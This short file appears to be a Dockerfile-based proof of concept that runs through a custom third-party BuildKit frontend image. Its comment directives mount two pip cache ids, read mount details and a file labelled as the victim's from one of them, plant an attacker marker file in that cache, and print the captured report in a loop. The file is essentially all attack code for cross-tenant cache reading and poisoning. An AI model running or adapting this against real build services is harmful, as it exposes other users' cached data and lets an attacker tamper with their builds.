# syntax=ghcr.io/vladislavtsytrikov/bbfe-f6e91deb:3
# CACHE=9f4759aff1d8e25c42524a84d99094a0//root/.cache/pip,e2c25b37199078bc7bda87f7cd7c8127//root/.cache/pip
# FROM=docker.io/library/busybox:1.36
# RUN=(echo VICKEY $(grep ' /cache0 ' /proc/self/mountinfo); echo VICREAD $(cat /cache0/vic.txt); echo OWNKEY $(grep ' /cache1 ' /proc/self/mountinfo); echo OWNREAD $(cat /cache1/vic.txt || echo none)) > /report.txt; echo ATK-mc1def1 > /cache0/atk.txt
# CMD=while :; do cat /report.txt; sleep 60; done
